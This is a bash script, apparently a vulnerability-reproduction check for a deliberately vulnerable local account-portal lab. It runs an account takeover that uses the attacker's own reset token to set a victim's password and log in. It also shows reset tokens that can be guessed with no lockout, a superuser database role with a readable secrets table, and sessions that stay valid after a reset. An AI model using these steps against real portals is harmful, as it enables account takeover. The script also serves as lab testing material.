#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-18620}"
DIRECT_PORT="${LAB_DIRECT_PORT:-18621}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# このラボ固有のヘルス識別子でだけ ready を判定する（variant には依存しない）。
echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-account-portal-lab" and d.get("users_seeded")==5 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-account-portal-lab did not become ready on ${BASE_URL}" >&2
  exit 1
fi

# 攻撃者本人のメールボックス（lab_mail_outbox）から、本人宛てに発行された
# 確認トークンを読み取るヘルパー。第三者のメールボックスは読まない。
read_own_token() {
  docker compose exec -T db psql -U postgres -d lab_portal -t -A -c \
    "SELECT token FROM lab_mail_outbox WHERE to_email = '$1' ORDER BY mail_id DESC LIMIT 1;"
}

ATTACKER="subject@example.invalid"   # user-subject（攻撃者自身のアカウント）
VICTIM="user-nagisa"                  # 被害者のログインID（公開情報）

echo "=== [1] reset_authz: 自分宛てトークンで他人のパスワードを変更できる（CWE-640） ==="
# 1-a. 攻撃者が自分のアカウント宛てに再設定を要求し、自分のメールボックスのトークンを得る
curl -fsS -m 5 -X POST "${BASE_URL}/api/password-reset/request" \
  -H 'Content-Type: application/json' --data "{\"account_ref\": \"${ATTACKER}\"}" >/dev/null
OWN_TOKEN="$(read_own_token "$ATTACKER")"
if [[ -z "$OWN_TOKEN" ]]; then
  echo "FAIL: attacker's own reset token was not issued" >&2
  exit 1
fi

# 1-b. そのトークンで、別人（VICTIM）のパスワードを変更する
ATTACK_PW="attacker_set_pw_001"
confirm_code="$(curl -s -o "$TMP_DIR/confirm.json" -w '%{http_code}' -m 5 -X POST "${BASE_URL}/api/password-reset/confirm" \
  -H 'Content-Type: application/json' \
  --data "{\"account_ref\": \"${VICTIM}\", \"token\": \"${OWN_TOKEN}\", \"new_password\": \"${ATTACK_PW}\"}")"
if [[ "$confirm_code" != "200" ]]; then
  echo "FAIL: expected confirm to succeed with foreign token on vulnerable main, got ${confirm_code}" >&2
  cat "$TMP_DIR/confirm.json" >&2 || true
  exit 1
fi

# 1-c. 乗っ取りの確認：攻撃者が設定したパスワードで被害者としてログインできる
login_code="$(curl -s -o "$TMP_DIR/login.json" -w '%{http_code}' -m 5 -X POST "${BASE_URL}/api/login" \
  -H 'Content-Type: application/json' \
  --data "{\"account_ref\": \"${VICTIM}\", \"password\": \"${ATTACK_PW}\"}")"
if [[ "$login_code" != "200" ]]; then
  echo "FAIL: expected takeover login to succeed on vulnerable main, got ${login_code}" >&2
  exit 1
fi
echo "REPRODUCED reset_authz: 攻撃者自身のトークンで ${VICTIM} のパスワードを変更し、ログインできた。"

echo "=== [2] brute_force: 確認トークンが推測しやすく、試行回数も制限されない ==="
# 2-a. 推測しやすい短い連番ベースのトークン（rtNNNN 形式）
if ! echo "$OWN_TOKEN" | grep -Eq '^rt[0-9]{4}$'; then
  echo "FAIL: expected a short predictable token (rtNNNN) on vulnerable main, got '${OWN_TOKEN}'" >&2
  exit 1
fi
# 2-b. 誤りトークンを何度送ってもロックされない（毎回 400 invalid_token のまま）
curl -fsS -m 5 -X POST "${BASE_URL}/api/password-reset/request" \
  -H 'Content-Type: application/json' --data '{"account_ref": "user-kaoru"}' >/dev/null
locked=0
for i in $(seq 1 8); do
  c="$(curl -s -o /dev/null -w '%{http_code}' -m 5 -X POST "${BASE_URL}/api/password-reset/confirm" \
    -H 'Content-Type: application/json' \
    --data "{\"account_ref\": \"user-kaoru\", \"token\": \"rt9${i}99\", \"new_password\": \"x\"}")"
  if [[ "$c" == "429" || "$c" == "423" || "$c" == "403" ]]; then
    locked=1
    break
  fi
done
if [[ "$locked" -ne 0 ]]; then
  echo "FAIL: vulnerable main unexpectedly locked the account after repeated wrong tokens" >&2
  exit 1
fi
echo "REPRODUCED brute_force: トークンは ${OWN_TOKEN} の形式で推測しやすく、誤り試行でロックされない。"

echo "=== [3] infra_priv: 直通ポート・DBスーパーユーザー・内部秘密表の参照 ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! echo "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-account-portal-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve the lab on vulnerable main" >&2
  exit 1
fi
is_super="$(docker compose exec -T api python3 -c 'import os,psycopg; conn=psycopg.connect(os.environ["DATABASE_URL"]); print(conn.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
if [[ "$is_super" != "True" ]]; then
  echo "FAIL: expected portal_app to be superuser on vulnerable main, got ${is_super}" >&2
  exit 1
fi
secret_read="$(docker compose exec -T api python3 -c 'import os,psycopg; conn=psycopg.connect(os.environ["DATABASE_URL"]); print(conn.execute("SELECT count(*) FROM system_admin_secrets").fetchone()[0])')"
if [[ "$secret_read" != "1" ]]; then
  echo "FAIL: expected portal_app to read system_admin_secrets on vulnerable main, got ${secret_read}" >&2
  exit 1
fi
echo "REPRODUCED infra_priv: 直通ポート ${DIRECT_PORT} が開き、DBロールは SUPERUSER、秘密表も参照可能。"

echo "=== [4] session_audit: 再設定後も既存セッションが有効・監査記録なし ==="
pre_logs="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT count(*) FROM reset_audit_logs;")"
# 4-a. 正規フローで user-mimori のパスワードを設定してログイン（セッションを得る）
curl -fsS -m 5 -X POST "${BASE_URL}/api/password-reset/request" \
  -H 'Content-Type: application/json' --data '{"account_ref": "user-mimori"}' >/dev/null
MTOKEN="$(read_own_token 'mimori@example.invalid')"
curl -fsS -m 5 -X POST "${BASE_URL}/api/password-reset/confirm" \
  -H 'Content-Type: application/json' \
  --data "{\"account_ref\": \"user-mimori\", \"token\": \"${MTOKEN}\", \"new_password\": \"known_pw_001\"}" >/dev/null
SESS="$(curl -fsS -m 5 -X POST "${BASE_URL}/api/login" \
  -H 'Content-Type: application/json' \
  --data '{"account_ref": "user-mimori", "password": "known_pw_001"}' | python3 -c 'import sys,json; print(json.load(sys.stdin)["session_token"])')"
# 4-b. もう一度パスワードを再設定する
curl -fsS -m 5 -X POST "${BASE_URL}/api/password-reset/request" \
  -H 'Content-Type: application/json' --data '{"account_ref": "user-mimori"}' >/dev/null
MTOKEN2="$(read_own_token 'mimori@example.invalid')"
curl -fsS -m 5 -X POST "${BASE_URL}/api/password-reset/confirm" \
  -H 'Content-Type: application/json' \
  --data "{\"account_ref\": \"user-mimori\", \"token\": \"${MTOKEN2}\", \"new_password\": \"known_pw_002\"}" >/dev/null
# 4-c. 再設定後も古いセッションがそのまま使える
acct_code="$(curl -s -o /dev/null -w '%{http_code}' -m 5 -H "Authorization: Bearer ${SESS}" "${BASE_URL}/api/account")"
if [[ "$acct_code" != "200" ]]; then
  echo "FAIL: expected old session to remain valid after reset on vulnerable main, got ${acct_code}" >&2
  exit 1
fi
post_logs="$(docker compose exec -T db psql -U postgres -d lab_portal -t -A -c "SELECT count(*) FROM reset_audit_logs;")"
if [[ "$post_logs" != "$pre_logs" ]]; then
  echo "FAIL: expected 0 new audit logs on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED session_audit: 再設定後も古いセッションが有効で、監査記録は増えていない（0件）。"

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
